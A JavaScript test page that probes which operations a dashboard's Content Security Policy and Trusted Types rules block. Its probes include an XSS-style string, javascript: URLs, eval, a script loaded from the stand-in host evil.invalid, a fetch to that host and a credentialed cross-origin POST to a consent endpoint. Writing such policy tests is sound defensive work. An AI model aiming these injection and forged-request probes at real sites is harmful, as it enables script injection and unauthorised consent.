// The page of the spikes: the dashboard's one declared routine, written
// without a library (Q49), and probes of what the policy stops (Q51).
const HUB = location.hash.slice(1); // the Hub's origin, given by the runner
const ATTRS = new Set(["href", "id", "class", "title", "aria-label", "type", "value"]);

// The routine: text through textContent, a fixed list of attributes, and a
// check of links. Nothing here builds markup from text.
function el(tag, props, ...kids) {
  const e = document.createElement(tag);
  for (const [k, v] of Object.entries(props || {})) {
    if (!ATTRS.has(k)) throw new Error("attribute not allowed: " + k);
    if (k === "href" && !/^(https?:\/\/|\/)/.test(v)) throw new Error("link refused");
    e.setAttribute(k, v);
  }
  for (const kid of kids) e.append(typeof kid === "string" ? document.createTextNode(kid) : kid);
  return e;
}

async function attempt(f) {
  try { return {ok: true, value: await f()}; }
  catch (e) { return {ok: false, error: e.name + ": " + String(e.message).slice(0, 90)}; }
}

const later = (f) => new Promise((done) => setTimeout(() => done(attempt(f)), 0));

window.spike = {
  trustedTypesAvailable: () => typeof window.trustedTypes !== "undefined",
  routine: () => attempt(() => {
    const out = document.getElementById("out");
    out.replaceChildren(el("a", {href: "/x", title: "<b>"}, "<img src=x onerror=1>"));
    return out.innerHTML; // reading is allowed
  }),
  badAttribute: () => attempt(() => el("a", {onclick: "1"}, "x")),
  badLink: () => attempt(() => el("a", {href: "javascript:1"}, "x")),
  innerHTML: () => attempt(() => { document.createElement("div").innerHTML = "<b>x</b>"; return "assigned"; }),
  insertAdjacent: () => attempt(() => { document.body.insertAdjacentHTML("beforeend", "<b>x</b>"); return "assigned"; }),
  outerHTML: () => attempt(() => { const d = document.createElement("div"); document.body.append(d); d.outerHTML = "<i>x</i>"; return "assigned"; }),
  scriptText: () => attempt(() => { const s = document.createElement("script"); s.textContent = "window.__ran=1"; document.body.append(s); return String(window.__ran); }),
  scriptSrc: () => attempt(async () => {
    const s = document.createElement("script"); s.src = "http://evil.invalid/x.js";
    document.body.append(s); await new Promise(r => setTimeout(r, 400)); return "appended";
  }),
  // Run from a timer of the page: a call made through the test driver is
  // exempt from the policy's rule on evaluation, and would show nothing.
  evaluate: () => later(() => eval("1+1")),
  newFunction: () => later(() => new Function("return 1")()),
  setTimeoutString: () => attempt(() => { setTimeout("window.__t=1", 0); return "set"; }),
  otherPolicy: () => attempt(() => window.trustedTypes.createPolicy("other", {createHTML: s => s}) && "created"),
  declaredPolicy: () => attempt(() => window.trustedTypes.createPolicy("openseat-dash", {createHTML: s => s}) && "created"),
  worker: () => attempt(() => new Worker("/app.js") && "created"),
  frame: () => attempt(async () => {
    const f = document.createElement("iframe"); f.src = HUB + "/auth/form"; document.body.append(f);
    await new Promise(r => setTimeout(r, 400)); return "appended";
  }),
  javascriptUrl: () => attempt(async () => {
    const a = el("a", {href: "/x"}); a.href = "javascript:window.__j=1"; document.body.append(a); a.click();
    await new Promise(r => setTimeout(r, 200)); return String(window.__j);
  }),
  connectElsewhere: () => attempt(() => fetch("http://evil.invalid/").then(r => r.status)),
  // A call to the Hub's API with a token in a header; the answer is read as
  // a stream, and the arrival time of each line is kept (Q51).
  stream: () => attempt(async () => {
    const r = await fetch(HUB + "/api/v1/stream", {headers: {Authorization: "Bearer t"}, credentials: "omit"});
    const reader = r.body.pipeThrough(new TextDecoderStream()).getReader();
    const lines = []; const t0 = performance.now(); let buf = "";
    for (;;) {
      const {value, done} = await reader.read();
      if (done) break;
      buf += value;
      for (let i; (i = buf.indexOf("\n")) >= 0; buf = buf.slice(i + 1)) lines.push(Math.round(performance.now() - t0));
    }
    return {status: r.status, lines};
  }),
  ping: (init) => attempt(async () => (await fetch(HUB + "/api/v1/ping", init)).status),
  // A change of a Hub page by script (Q52): the browser sends it, the
  // script reads nothing, the Hub refuses it by the Origin it carries.
  consent: () => attempt(async () => {
    const r = await fetch(HUB + "/auth/consent", {method: "POST", mode: "no-cors", credentials: "include",
      headers: {"Content-Type": "application/x-www-form-urlencoded"}, body: "approve=1"});
    return {type: r.type, status: r.status};
  }),
};
